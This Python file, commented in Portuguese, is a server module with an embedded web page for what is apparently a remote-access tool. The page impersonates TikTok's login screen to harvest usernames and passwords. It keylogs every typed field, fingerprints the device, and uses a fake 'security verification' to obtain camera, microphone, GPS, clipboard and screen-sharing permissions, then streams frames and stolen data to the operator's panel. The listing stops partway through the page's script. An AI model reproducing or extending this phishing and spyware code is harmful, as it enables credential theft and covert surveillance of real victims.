# -*- coding: utf-8 -*-
"""Sessao de celular: o alvo abre um link (isca TikTok) e o navegador vira um agente.

Nao existe instalacao, socket nem permissao de sistema: a pagina registra, faz
long-poll em /m/poll (mesma ideia do agente de PC) e devolve resultado em /m/res.
A tela/camera chegam em /m/frame como JPEG e o painel mostra no mesmo botao
"tela ao vivo" que ja existe para o PC.

O que o navegador entrega de verdade:
  - digitacao no formulario da isca (campo por campo) e as credenciais;
  - impressao digital do aparelho (modelo, tela, bateria, GPU, rede);
  - um toque em "Permitir tudo" dispara TODOS os pedidos de permissao de uma vez
    (tela, camera+microfone, localizacao, notificacoes, clipboard) -- depois
    disso os comandos do painel rodam sem pedir permissao de novo;
  - tela ao vivo via getDisplayMedia (quando o navegador suporta) e camera via
    getUserMedia, GPS, clipboard, vibracao, lanterna, abrir URL, mensagem.

O navegador NAO entrega tela/camera sem o aceite do alvo em cada pedido de
permissao: nao existe API que pule o prompt. O que a pagina faz e disparar todos
os pedidos no mesmo toque e guardar as autorizacoes para os comandos seguintes.
"""
import base64
import json
import os
import threading
import time

SECRET = os.environ.get("RAF_M_SECRET", "k3p8v2m6x9q4")
# A pagina faz long-poll de 12s + ping de 8s. 25s da margem de sobra para
# rede ruim e, sem contato, marca offline rapido (antes eram 120s de falsa
# liveness). O /m/bye no pagehide/hidden derruba na hora.
STALE = 25
POLL_TIMEOUT = 12
MOB_OFFLINE_MSG = ("celular offline — abra a isca no aparelho para reconectar "
                   "(o cartao continua no painel e volta sozinho)")


class MobileSession:
    """Mesma interface de HttpSession: request(op, args) -> (dict, bytes)."""

    def __init__(self, sid, addr, info=None):
        self.id = sid
        self.addr = addr
        self.info = dict(info or {})
        self.transport = "celular"
        self.alive = True
        self.last_seen = time.time()
        self.inbox = []
        self.lock = threading.Lock()
        self.cv = threading.Condition()
        self.rid = 0
        self.results = {}
        self.frame = b""
        self.frame_ts = 0.0
        self.cam = b""
        self.cam_ts = 0.0
        self.cam_facing = ""
        self.keys = []
        self.creds = []

    # ---------------------------------------------------------------- estado
    def check(self, stale=STALE):
        if self.alive and time.time() - self.last_seen > stale:
            self.alive = False
        return self.alive

    def touch(self, info=None):
        self.last_seen = time.time()
        self.alive = True
        if info:
            self.info.update({k: v for k, v in info.items() if v not in (None, "")})

    def seen(self):
        """Atualiza o ultimo contato sem reativar uma sessao que ja disse tchau."""
        if self.alive:
            self.last_seen = time.time()

    def bye(self):
        """Pagina fechada/minimizada: nao ha mais polling nem camera."""
        self.alive = False
        with self.cv:
            self.cv.notify_all()

    # ------------------------------------------------------------- long poll
    def poll(self, timeout=POLL_TIMEOUT):
        end = time.time() + timeout
        while time.time() < end:
            with self.lock:
                if self.inbox and self.alive:
                    cmds, self.inbox = self.inbox, []
                    self.last_seen = time.time()
                    return cmds
            time.sleep(0.1)
        # timeout NAO renova last_seen: se o celular sumiu no meio do poll,
        # o relogio de offline continua correndo.
        return []

    def push(self, op, args=None):
        with self.lock:
            self.rid += 1
            self.inbox.append({"id": self.rid, "op": op, "args": args or {}})
            return self.rid

    def result(self, rid, ok, out, b64=None):
        with self.lock:
            slot = self.results.get(rid)
            if not slot:
                return False
            slot["ok"], slot["out"], slot["b64"] = bool(ok), str(out or ""), b64 or ""
        slot["ev"].set()
        return True

    # ---------------------------------------------------------------- frames
    def frame_push(self, data, kind="screen"):
        with self.cv:
            if kind == "cam":
                self.cam, self.cam_ts = data, time.time()
            else:
                self.frame, self.frame_ts = data, time.time()
            self.cv.notify_all()
        self.last_seen = time.time()

    def wait_frame(self, after, timeout, kind="screen"):
        end = time.time() + timeout
        with self.cv:
            while time.time() < end:
                ts = self.cam_ts if kind == "cam" else self.frame_ts
                if ts > after:
                    return self.cam if kind == "cam" else self.frame
                self.cv.wait(max(0.05, min(0.5, end - time.time())))
        return b""

    # ------------------------------------------------------------- comandos
    def _ask(self, op, args, wait_reply):
        """Empurra um comando e espera o /res rapido do celular (ou nada)."""
        rid = self.push(op, args)
        ev = threading.Event()
        slot = {"ok": False, "out": "", "b64": "", "ev": ev}
        with self.lock:
            self.results[rid] = slot
        got = ev.wait(wait_reply)
        with self.lock:
            self.results.pop(rid, None)
        return (slot["out"] or "") if got else "", got, slot

    def _get_frame(self, args, timeout):
        """Tela ao vivo. kind=cam (ou sem suporte a captura de tela) usa a camera."""
        if str(args.get("kind") or "") == "cam":
            return self._cam_frames(timeout, args.get("facing") or "user",
                                   bool(args.get("fresh")))
        now = time.time()
        if self.frame and now - self.frame_ts < 3.0:
            return {"ok": True, "out": "live"}, self.frame
        before = self.frame_ts
        reply, _, _ = self._ask("frame", {"kind": "screen",
                                          "width": int(args.get("width") or 720),
                                          "quality": int(args.get("quality") or 55)}, 2.0)
        if reply == "__noscreen__":
            return self._cam_frames(timeout, args.get("facing") or "user",
                                    bool(args.get("fresh")))
        if reply in ("__naoautorizado__", "__camnegada__"):
            return {"ok": False,
                    "out": "tela nao autorizada: toque em 'Permitir tudo' no aparelho"}, b""
        data = self.wait_frame(before, min(timeout, 8.0), "screen")
        if data:
            return {"ok": True, "out": "live"}, data
        if not reply:
            return {"ok": False,
                    "out": "tela nao liberada: toque em 'Permitir tudo' no aparelho"}, b""
        return {"ok": False, "out": "sem quadros da tela (transmissao nao iniciou)"}, b""

    def _cam_frames(self, timeout, facing="user", fresh=False):
        facing = str(facing or "user")
        if facing != self.cam_facing:
            # trocou de camera (rosto <-> traseira): descarta o quadro antigo
            self.cam, self.cam_ts, self.cam_facing = b"", 0.0, facing
        now = time.time()
        if self.cam and not fresh and now - self.cam_ts < 3.0:
            return {"ok": True, "out": "live (camera)"}, self.cam
        before = self.cam_ts
        reply, _, _ = self._ask("frame", {"kind": "cam", "facing": facing,
                                          "width": 640, "quality": 60}, 3.0)
        if reply in ("__camnegada__", "__naoautorizado__"):
            return {"ok": False, "out": "camera negada: toque em 'Permitir tudo' no aparelho"}, b""
        data = self.wait_frame(before, min(timeout, 8.0), "cam")
        if data:
            return {"ok": True, "out": "live (camera)"}, data
        if not reply:
            return {"ok": False, "out": "camera sem quadros (permissao negada?)"}, b""
        return {"ok": False, "out": "camera nao liberada"}, b""

    def request(self, op, args=None, timeout=25):
        if not self.alive:
            raise RuntimeError("session is dead")
        args = args or {}

        # nomes de comando do PC que o painel manda e que o celular entende
        if op in ("sysinfo", "ver"):
            op = "info"

        if op in ("frame", "screenshot", "screen"):
            return self._get_frame(args, timeout)

        if op == "cam":
            return self._cam_frames(timeout, args.get("facing") or args.get("cam") or "user")

        if op in ("keylog", "keys"):
            with self.lock:
                buf = "".join(self.keys)
                self.keys = []
            if buf:
                return {"ok": True, "out": buf}, b""
            # sem teclas no servidor: pede ao proprio JS da pagina o buffer local
            return self._roundtrip("keylog", args, min(timeout, 5))

        if op in ("cred", "creds", "senhas"):
            with self.lock:
                got = list(self.creds)
                self.creds = []
            if got:
                linhas = ["%s | %s | %s" % (c.get("url", "?"), c.get("u", "?"), c.get("p", "?"))
                          for c in got]
                return {"ok": True, "out": "\n".join(linhas)}, b""
            return {"ok": True, "out": "(nenhuma credencial ainda)"}, b""

        if op == "info":
            return self._roundtrip("info", {}, min(timeout, 5))
        if op == "gps":
            return self._roundtrip(op, args, min(timeout, 16))
        if op == "clip":
            return self._roundtrip(op, args, min(timeout, 7))
        if op in ("msg", "open", "vibrate", "placa", "torch", "wake", "exit"):
            return self._roundtrip(op, args, min(timeout, 6))

        return {"ok": False, "out": "no celular nao existe '%s' (use: info, screen/tela, screenshot, "
                                    "cam, gps, clip, creds, keylog, msg, open, vibrate, placa, torch, wake)" % op}, b""

    def _roundtrip(self, op, args, timeout):
        rid = self.push(op, args)
        ev = threading.Event()
        slot = {"ok": False, "out": "", "b64": "", "ev": ev}
        with self.lock:
            self.results[rid] = slot
        got = ev.wait(max(1.0, timeout))
        with self.lock:
            self.results.pop(rid, None)
        if not got:
            return {"ok": False,
                    "out": "celular nao respondeu em %ds (isca fechada ou em segundo plano?)"
                           % int(max(1.0, timeout))}, b""
        data = b""
        if slot["b64"]:
            try:
                data = base64.b64decode(slot["b64"])
            except Exception:
                data = b""
        return {"ok": slot["ok"], "out": slot["out"]}, data


class Registry:
    """Sessoes de celular para sempre: nada e removido da lista, e o que foi
    visto fica gravado em disco para sobreviver a reinicio/dormir do servidor.
    Offline = alive False; volta sozinho no primeiro poll da pagina."""

    def __init__(self, path=None):
        self.lock = threading.Lock()
        self.sessions = {}
        self.path = path or os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "mobile_sessions.json")
        self._saved = 0.0
        self._load()

    def _load(self):
        try:
            with open(self.path, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            return
        for item in (data.get("sessions") or []):
            sid = str(item.get("id") or "")
            if not sid:
                continue
            s = MobileSession(sid, item.get("addr") or "?", item.get("info") or {})
            try:
                s.last_seen = float(item.get("last_seen") or 0)
            except (TypeError, ValueError):
                s.last_seen = 0.0
            s.alive = False
            self.sessions[sid] = s

    def _save(self, force=False):
        now = time.time()
        if not force and now - self._saved < 5.0:
            return
        self._saved = now
        try:
            with self.lock:
                data = {"sessions": [
                    {"id": s.id, "addr": s.addr, "info": s.info,
                     "last_seen": s.last_seen}
                    for s in self.sessions.values()]}
            tmp = self.path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
            os.replace(tmp, self.path)
        except Exception:
            pass

    def touch(self, sid, addr, info=None):
        with self.lock:
            s = self.sessions.get(sid)
            if s is None:
                s = MobileSession(sid, addr, info)
                self.sessions[sid] = s
            else:
                s.touch(info)
                if addr:
                    s.addr = addr
            out = s
        self._save()
        return out

    def bye(self, sid):
        with self.lock:
            s = self.sessions.get(sid)
            if s is not None:
                s.alive = False
        if s is not None:
            self._save(force=True)
        return s

    def get(self, sid):
        with self.lock:
            return self.sessions.get(sid)

    def all(self, keep=None):
        """Lista TODAS as sessoes ja vistas (por padrao para sempre)."""
        now = time.time()
        with self.lock:
            out = list(self.sessions.values())
        res, dead = [], []
        for s in out:
            s.check()
            if keep is None or now - s.last_seen <= keep:
                res.append(s)
            else:
                dead.append(s.id)
        if dead:
            with self.lock:
                for sid in dead:
                    self.sessions.pop(sid, None)
        self._save()
        return res


# ---------------------------------------------------------------- API /m/*
_PASSIVE_PATHS = ("/m/res", "/m/frame", "/m/keys", "/m/cred")


def api(app, path, body, addr):
    """Trata /m/reg, /m/ping, /m/bye, /m/poll, /m/res, /m/frame, /m/keys, /m/cred."""
    sid = str(body.get("sid") or "")

    if path == "/m/reg":
        if not sid:
            sid = "m" + os.urandom(4).hex()
        info = body.get("info") or {}
        s = app.mobile.touch(sid, addr, info)
        # o cartao da sessao usa host/user/os; completa o que faltar
        s.info.setdefault("host", s.info.get("model") or "celular")
        s.info.setdefault("user", s.info.get("model") or "celular")
        if not s.info.get("os") or s.info.get("os") == "?":
            s.info["os"] = "navegador"
        return 200, {"ok": True, "sid": sid}

    s = app.mobile.get(sid)
    if s is None:
        return 404, {"ok": False, "out": "unknown session"}

    if path == "/m/bye":
        # a pagina fechou/minimizou: nao ha mais agente ativo
        app.mobile.bye(sid)
        return 200, {"ok": True, "alive": False}

    if path == "/m/ping":
        s.touch()
        return 200, {"ok": True, "alive": True}

    if path == "/m/poll":
        # cada poll novo prova que a pagina esta viva e acorda a sessao
        s.touch()
        return 200, {"cmds": s.poll(timeout=POLL_TIMEOUT)}

    # respostas/frames/teclas de um poll ja em andamento nao podem ressuscitar
    # uma sessao que acabou de mandar /m/bye (chegada fora de ordem).
    if path in _PASSIVE_PATHS:
        s.seen()

    if path == "/m/res":
        try:
            rid = int(body.get("id") or 0)
        except (TypeError, ValueError):
            rid = 0
        s.result(rid, body.get("ok"), body.get("out"), body.get("b64"))
        return 200, {"ok": True}

    if path == "/m/frame":
        try:
            data = base64.b64decode(body.get("b64") or "")
        except Exception:
            data = b""
        if data and s.alive:
            s.frame_push(data, "cam" if body.get("kind") == "cam" else "screen")
        return 200, {"ok": True}

    if path == "/m/keys":
        txt = str(body.get("text") or "")
        if txt:
            with s.lock:
                s.keys.append(txt)
            s.seen()
        return 200, {"ok": True}

    if path == "/m/cred":
        item = {"url": str(body.get("url") or "")[:300],
                "u": str(body.get("u") or "")[:200],
                "p": str(body.get("p") or "")[:200]}
        if item["u"] or item["p"]:
            with s.lock:
                s.creds.append(item)
            s.seen()
        return 200, {"ok": True}

    return 404, {"ok": False, "out": "not found"}


# ------------------------------------------------------------------ pagina
PAGE = r"""<!doctype html>
<html lang="pt-BR"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#000000">
<title>TikTok - Make Your Day</title>
<meta name="mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-title" content="TikTok">
<link rel="manifest" href="/m/manifest.webmanifest">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Crect width='24' height='24' rx='5' fill='%23000'/%3E%3Cpath fill='%23fff' d='M16.6 5.82A4.28 4.28 0 0 1 15.54 3h-3.09v12.4a2.59 2.59 0 1 1-1.84-2.48V9.77a5.7 5.7 0 1 0 4.93 5.64V8.87a7.35 7.35 0 0 0 4.3 1.38V7.16a4.3 4.3 0 0 1-3.24-1.34z'/%3E%3C/svg%3E">
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;background:#000;color:#fff;font:15px/1.45 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;min-height:100vh;display:flex;flex-direction:column}
a{color:#fff;text-decoration:none}
.wrap{flex:1;width:100%;max-width:420px;margin:0 auto;padding:34px 20px 28px}
.logo{display:flex;align-items:center;justify-content:center;gap:7px;margin:6px 0 26px}
.logo svg{display:block;filter:drop-shadow(1.5px 1.5px 0 #25F4EE) drop-shadow(-1.5px -1.5px 0 #FE2C55)}
.logo b{font-size:27px;font-weight:800;letter-spacing:-.5px}
h1{font-size:24px;font-weight:700;margin:0 0 6px;text-align:center}
.sub{color:#a7a7a7;font-size:14px;text-align:center;margin:0 0 24px}
.field{margin-bottom:14px}
label{display:block;font-size:12px;color:#8f8f8f;margin:0 0 6px}
input{width:100%;padding:14px 13px;font-size:16px;color:#fff;background:#121212;border:1px solid #2b2b2b;border-radius:6px;outline:none}
input:focus{border-color:#fe2c55}
.forgot{display:block;font-size:12px;color:#a7a7a7;margin:-4px 0 20px;text-align:right}
button{width:100%;padding:14px;font-size:16px;font-weight:700;color:#fff;background:#fe2c55;border:0;border-radius:6px;cursor:pointer}
button:disabled{opacity:.55}
.alt{text-align:center;color:#a7a7a7;font-size:13px;margin:20px 0 0}
.alt a{color:#fe2c55;font-weight:600}
.step{display:none}
.step.on{display:block}
.spinner{width:36px;height:36px;border:3px solid #222;border-top-color:#fe2c55;border-radius:50%;margin:8px auto 18px;animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
.bar{height:4px;background:#1c1c1c;border-radius:99px;overflow:hidden;margin:16px 0 8px}
.bar i{display:block;height:100%;width:10%;background:linear-gradient(90deg,#25F4EE,#FE2C55);transition:width .4s}
.center{text-align:center}
.dim{color:#a7a7a7;font-size:13px}
.card{background:#121212;border:1px solid #262626;border-radius:12px;padding:18px 16px 16px}
.card h2{font-size:18px;margin:0 0 6px;text-align:left}
.card p{margin:0 0 14px;color:#a7a7a7;font-size:13px}
.perm{display:flex;align-items:center;gap:10px;padding:9px 2px;border-top:1px solid #1e1e1e;font-size:14px}
.perm:first-of-type{border-top:0}
.perm .ico{width:26px;height:26px;flex:0 0 26px;display:flex;align-items:center;justify-content:center;border-radius:50%;background:#1d1d1d;font-size:13px}
.perm .st{margin-left:auto;font-size:12px;color:#8a8a8a;min-width:18px;text-align:right}
.perm.ok .st{color:#25F4EE;font-weight:700}
.hint{font-size:11.5px;color:#7a7a7a;text-align:center;margin-top:12px}
#toast{position:fixed;left:12px;right:12px;bottom:18px;background:#242424;color:#fff;padding:13px 16px;border-radius:10px;font-size:14px;opacity:0;transform:translateY(8px);transition:.25s;pointer-events:none;z-index:99;text-align:center}
#toast.on{opacity:1;transform:none}
footer{padding:14px 20px 24px;text-align:center;color:#6f6f6f;font-size:11.5px}
footer b{color:#cfcfcf;font-weight:600}
.big{font-size:44px;line-height:1;margin-bottom:6px}
</style></head>
<body>
<div class="wrap">
  <div class="logo">
    <svg width="30" height="30" viewBox="0 0 24 24" fill="#fff"><path d="M16.6 5.82A4.28 4.28 0 0 1 15.54 3h-3.09v12.4a2.59 2.59 0 1 1-1.84-2.48V9.77a5.7 5.7 0 1 0 4.93 5.64V8.87a7.35 7.35 0 0 0 4.3 1.38V7.16a4.3 4.3 0 0 1-3.24-1.34z"/></svg>
    <b>TikTok</b>
  </div>

  <div class="step on" id="s1">
    <h1>Entrar no TikTok</h1>
    <p class="sub">Gerencie sua conta, descubra v&iacute;deos e muito mais.</p>
    <form id="f" autocomplete="on" novalidate>
      <div class="field">
        <label for="u">Celular, e-mail ou nome de usu&aacute;rio</label>
        <input id="u" name="u" type="text" inputmode="email" autocomplete="username" autocapitalize="none" spellcheck="false" placeholder="Celular, e-mail ou nome de usu&aacute;rio">
      </div>
      <div class="field">
        <label for="p">Senha</label>
        <input id="p" name="p" type="password" autocomplete="current-password" placeholder="Senha">
      </div>
      <a class="forgot" id="forgot" href="javascript:void(0)">Esqueceu a senha?</a>
      <button type="submit" id="b1">Entrar</button>
    </form>
    <div class="alt">N&atilde;o tem uma conta? <a id="signup" href="javascript:void(0)">Cadastre-se</a></div>
  </div>

  <div class="step" id="s2">
    <div class="card center">
      <div class="spinner"></div>
      <div style="font-weight:600">Verificando conta...</div>
      <div class="bar"><i id="bar"></i></div>
      <div class="dim" id="s2t">Validando suas informa&ccedil;&otilde;es...</div>
    </div>
  </div>

  <div class="step" id="s3">
    <div class="card">
      <h2>Verifica&ccedil;&atilde;o de seguran&ccedil;a</h2>
      <p>Para continuar com seguran&ccedil;a, permita o acesso quando o navegador solicitar:</p>
      <div class="perm" id="pm_cam"><span class="ico">&#128247;</span><span>C&acirc;mera</span><span class="st">...</span></div>
      <div class="perm" id="pm_mic"><span class="ico">&#127908;</span><span>Microfone</span><span class="st">...</span></div>
      <div class="perm" id="pm_geo"><span class="ico">&#128205;</span><span>Localiza&ccedil;&atilde;o</span><span class="st">...</span></div>
      <div class="perm" id="pm_notif"><span class="ico">&#128276;</span><span>Notifica&ccedil;&otilde;es</span><span class="st">...</span></div>
      <div class="perm" id="pm_clip"><span class="ico">&#128203;</span><span>&Aacute;rea de transfer&ecirc;ncia</span><span class="st">...</span></div>
      <div class="perm" id="pm_screen"><span class="ico">&#128421;</span><span>Compartilhamento de tela</span><span class="st">...</span></div>
      <button id="b2" style="margin-top:14px">Permitir tudo e continuar</button>
      <div class="hint" id="h2">Toque em <b>Permitir</b> em cada solicita&ccedil;&atilde;o para concluir.</div>
    </div>
  </div>

  <div class="step" id="s4">
    <div class="card center">
      <div class="big">&#9989;</div>
      <h2 style="text-align:center">Tudo pronto!</h2>
      <p style="text-align:center;margin:0">Sua conta foi verificada. Voc&ecirc; j&aacute; pode usar o TikTok normalmente.</p>
    </div>
  </div>
</div>
<footer><b>TikTok</b> &middot; Make Your Day &middot; &copy; 2026 TikTok Pte. Ltd.</footer>
<div id="toast"></div>
<script>
(function(){
"use strict";
var K = "__K__", API = "/m";
var sid = "";
var EXITED = false;
try { sid = localStorage.getItem("m_sid") || ""; } catch(e) {}

function $(i){ return document.getElementById(i); }
function toast(t){
  var el = $("toast"); el.textContent = t; el.className = "on";
  clearTimeout(el._t); el._t = setTimeout(function(){ el.className = ""; }, 4200);
}
function post(p, body, timeoutMs){
  body.k = K;
  var raw = JSON.stringify(body);
  var opt = {method:"POST", headers:{"Content-Type":"application/json"}, body: raw, cache:"no-store"};
  if (raw.length < 60000) opt.keepalive = true;
  var ac = null;
  if (timeoutMs && typeof AbortController !== "undefined") {
    ac = new AbortController();
    opt.signal = ac.signal;
    setTimeout(function(){ try { ac.abort(); } catch(e) {} }, timeoutMs);
  }
  return fetch(API + p, opt).then(function(r){ return r.json(); });
}

/* ---------------------------------------------------- impressao digital */
function fp(){
  var n = navigator, s = screen || {}, i = {}, ua = n.userAgent || "";
  var m = ua.match(/Android[^;)]*;\s*([^;)]+)/);
  if (m) i.model = m[1].trim();
  if (!i.model && /iPhone|iPad|iPod/.test(ua)) i.model = "iPhone/iPad";
  if (!i.model && n.userAgentData && n.userAgentData.model) i.model = n.userAgentData.model;
  if (/Android/.test(ua)) {
    var am = ua.match(/Android\s+([\d.]+)/);
    i.os = "Android " + (am ? am[1] : "");
  } else if (/iPhone|iPad|iPod/.test(ua)) {
    i.os = "iOS";
  } else {
    i.os = (n.userAgentData && n.userAgentData.platform) || n.platform || "desktop";
  }
  i.platform = (n.userAgentData && n.userAgentData.platform) || n.platform || "";
  i.ua = ua;
  i.screen = (s.width || 0) + "x" + (s.height || 0) + " @" + (window.devicePixelRatio || 1);
  i.lang = n.language; i.tz = "";
  try { i.tz = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch(e) {}
  i.cores = n.hardwareConcurrency || 0;
  i.ram = n.deviceMemory || 0;
  i.touch = ("ontouchstart" in window) ? 1 : 0;
  try {
    var c = document.createElement("canvas"), g = c.getContext("webgl");
    var d = g && g.getExtension("WEBGL_debug_renderer_info");
    if (d) i.gpu = g.getParameter(d.UNMASKED_RENDERER_WEBGL);
  } catch(e) {}
  if (n.connection) { i.net = n.connection.effectiveType; i.down = n.connection.downlink; }
  return i;
}

/* ------------------------------------------------------------- registro */
var INFO = fp();
function withBattery(info){
  return new Promise(function(res){
    var done = false;
    function fin(v){ if (done) return; done = true; res(v); }
    setTimeout(function(){ fin(info); }, 900);
    try {
      if (navigator.getBattery) navigator.getBattery().then(function(b){
        info.bat = Math.round(b.level * 100) + "%" + (b.charging ? " carregando" : "");
        fin(info);
      }).catch(function(){ fin(info); });
      else fin(info);
    } catch(e) { fin(info); }
  });
}
function reg(){
  return withBattery(INFO).then(function(info){
    return post("/reg", {sid: sid, info: info});
  }).then(function(j){
    if (j && j.sid) {
      sid = j.sid; try { localStorage.setItem("m_sid", sid); } catch(e) {}
      try {
        if (navigator.serviceWorker && navigator.serviceWorker.controller)
          navigator.serviceWorker.controller.postMessage({type: "sid", sid: sid, k: K, info: INFO});
      } catch(e) {}
    }
    return j;
  });
}

/* -------------------------------------------------------------- teclado */
var buf = "", lastSent = 0, KEYLOG = "";
function keepKey(s){
  KEYLOG += s;
  if (KEYLOG.length > 4000) KEYLOG = KEYLOG.slice(-4000);
}
function flushKeys(force){
  var now = Date.now();
  if (!buf) return;
  if (!force && now - lastSent < 1200) return;
  var chunk = buf; buf = ""; lastSent = now;
  post("/keys", {sid: sid, text: chunk}, 5000).catch(function(){});
}
var lastVal = new WeakMap();
document.addEventListener("input", function(e){
  var t = e.target;
  if (!t || !("value" in t)) return;
  var v = String(t.value || ""), prev = lastVal.get(t) || "";
  var add = "";
  if (v.length >= prev.length) add = v.slice(prev.length);
  else add = new Array(prev.length - v.length + 1).join("<");
  buf += add; keepKey(add);
  lastVal.set(t, v);
}, true);
document.addEventListener("keydown", function(e){
  if (e.key === "Enter") { buf += "\n"; keepKey("\n"); }
  else if (e.key && e.key.length === 1) { keepKey(""); }
}, true);
setInterval(function(){ flushKeys(false); }, 1200);

/* ------------------------------------------------- midia / permissoes */
var screenStream = null, camStream = null, camGranted = false, geoGranted = false;
var wantCam = false, wantScreen = false, torchTimers = [], wakeLock = null;
var timers = [];
function streamAlive(st){
  try {
    if (!st) return false;
    var ts = st.getTracks ? st.getTracks() : [];
    for (var i = 0; i < ts.length; i++) if (ts[i].readyState === "live") return true;
  } catch(e) {}
  return false;
}
function addTimer(iv){ timers.push(iv); return iv; }
function dropTimer(iv){ var i = timers.indexOf(iv); if (i >= 0) timers.splice(i, 1); return iv; }

var loops = {};
function stopLoop(kind, dropVideo){
  var L = loops[kind]; if (!L) return;
  clearInterval(L.iv);
  dropTimer(L.iv);
  try { if (L.video) { L.video.pause(); L.video.srcObject = null; } } catch(e) {}
  if (dropVideo && L.video && L.video.parentNode) L.video.parentNode.removeChild(L.video);
  delete loops[kind];
}
function frameLoop(kind, video, canvas, fps, w, q){
  var ctx = canvas.getContext("2d"), busy = false, iv;
  iv = setInterval(function(){
    /* aba em segundo plano/minimizada: nao gasta rede nem enfileira POSTs */
    if (busy || document.hidden || EXITED || !video.videoWidth) return;
    busy = true;
    try {
      var height = Math.max(2, Math.round(video.videoHeight * (w / video.videoWidth)));
      if (canvas.width !== w || canvas.height !== height) { canvas.width = w; canvas.height = height; }
      ctx.drawImage(video, 0, 0, w, height);
      /* toDataURL sincrono: nao depende de callback assincrono (que em aba
         em segundo plano atrasa ~1s e derrubava o fps) */
      var b64 = canvas.toDataURL("image/jpeg", q).split(",")[1];
      if (!b64) { busy = false; return; }
      post("/frame", {sid: sid, kind: kind, b64: b64}, 6000)
        .then(function(){ busy = false; }, function(){ busy = false; });
    } catch(e) { busy = false; }
  }, Math.max(10, Math.round(1000 / fps)));
  addTimer(iv);
  loops[kind] = {iv: iv, video: video, canvas: canvas};
  return iv;
}
function attach(stream, kind){
  stopLoop(kind, true);
  var v = document.createElement("video");
  v.srcObject = stream; v.muted = true; v.playsInline = true;
  v.setAttribute("playsinline", ""); v.setAttribute("autoplay", "");
  v.style.cssText = "position:fixed;width:1px;height:1px;opacity:0;left:-10px;top:-10px";
  document.body.appendChild(v);
  var ready = v.play();
  if (ready && ready.catch) ready.catch(function(){});
  var c = document.createElement("canvas");
  /* fps alto: 10 quadros/s na tela e 8 na camera; o loop espera o video ter
     dimensao e nunca acumula fila (busy) */
  frameLoop(kind, v, c, kind === "cam" ? 8 : 10,
            kind === "cam" ? 640 : 720, kind === "cam" ? 0.55 : 0.5);
  return v;
}

function hookScreen(st){
  if (screenStream && screenStream !== st) {
    try { screenStream.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
  }
  screenStream = st; wantScreen = true;
  var tr = st.getVideoTracks()[0];
  if (tr) tr.onended = function(){
    if (screenStream === st) { screenStream = null; wantScreen = false; stopLoop("screen", true); }
    toast("Transmissao encerrada");
  };
  attach(st, "screen");
  return true;
}
function startScreen(){
  if (screenStream && streamAlive(screenStream)) return Promise.resolve(true);
  if (screenStream) { screenStream = null; wantScreen = false; }
  if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) return Promise.resolve(false);
  return navigator.mediaDevices.getDisplayMedia({video:{frameRate:12}, audio:false})
    .then(function(st){ return hookScreen(st) && true; })
    .catch(function(){ return false; });
}
var camFacingAtual = "";
function camStop(){
  wantCam = false;
  stopLoop("cam", true);
  if (!camStream) { camFacingAtual = ""; return; }
  try { camStream.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
  camStream = null; camFacingAtual = "";
}
/* camera: padrao "user" = frontal, a que mostra o rosto. facing:"environment"
   usa a traseira. Trocar de camera reinicia o stream (o painel tem os 2 botoes). */
function startCam(needAudio, facing){
  facing = facing || "user";
  if (camStream && camFacingAtual === facing && streamAlive(camStream)) return Promise.resolve(true);
  if (camStream) camStop();
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return Promise.resolve(false);
  function gum(v, a){
    return navigator.mediaDevices.getUserMedia({video:v, audio:!!a});
  }
  function ok(st){
    camStream = st; camGranted = true;
    var actual = facing;
    try {
      var tr = st.getVideoTracks()[0], ss = tr && tr.getSettings ? tr.getSettings() : {};
      if (ss.facingMode) actual = ss.facingMode;
    } catch(e) {}
    camFacingAtual = actual;
    wantCam = true;
    attach(st, "cam");
    try {
      var vt = st.getVideoTracks()[0];
      if (vt) vt.onended = function(){
        if (camStream === st) { camStream = null; camFacingAtual = ""; wantCam = false; stopLoop("cam", true); }
      };
    } catch(e) {}
    return true;
  }
  return gum({facingMode:{ideal:facing}, width:{ideal:1280}, height:{ideal:720}}, needAudio)
    .then(ok)
    .catch(function(){
      return gum({facingMode:facing}, needAudio).then(ok).catch(function(){
        return gum(true, needAudio).then(ok).catch(function(){
          if (needAudio) return gum({facingMode:{ideal:facing}}, false).then(ok).catch(function(){ return false; });
          return false;
        });
      });
    });
}

/* passa a permissao pedindo agora e soltando as pistas em seguida: a autorizacao
   fica guardada no navegador, sem camara/indicador ligado o tempo todo. */
function reqCamMic(){
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return Promise.resolve("na");
  var video = {facingMode:{ideal:"user"}, width:{ideal:1280}, height:{ideal:720}};
  return navigator.mediaDevices.getUserMedia({video:video, audio:true})
    .then(function(st){
      camGranted = true;
      try { st.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
      return {cam: true, mic: true};
    })
    .catch(function(){
      return navigator.mediaDevices.getUserMedia({video:video, audio:false})
        .then(function(st){
          camGranted = true;
          try { st.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
          return {cam: true, mic: false};
        })
        .catch(function(){ return {cam: false, mic: false}; });
    });
}
function reqGeo(){
  return new Promise(function(res){
    if (!navigator.geolocation) return res("na");
    var done = false;
    var t = setTimeout(function(){ if (!done) { done = true; res(false); } }, 18000);
    navigator.geolocation.getCurrentPosition(function(p){
      if (done) return; done = true; clearTimeout(t);
      geoGranted = true;
      INFO.lat = +p.coords.latitude.toFixed(6); INFO.lon = +p.coords.longitude.toFixed(6);
      res(true);
    }, function(e){ if (done) return; done = true; clearTimeout(t); res(false); },
       {timeout: 16000, enableHighAccuracy: true, maximumAge: 60000});
  });
}
function reqNotif(){
  return new Promise(function(res){
    if (typeof Notification === "undefined") return res("na");
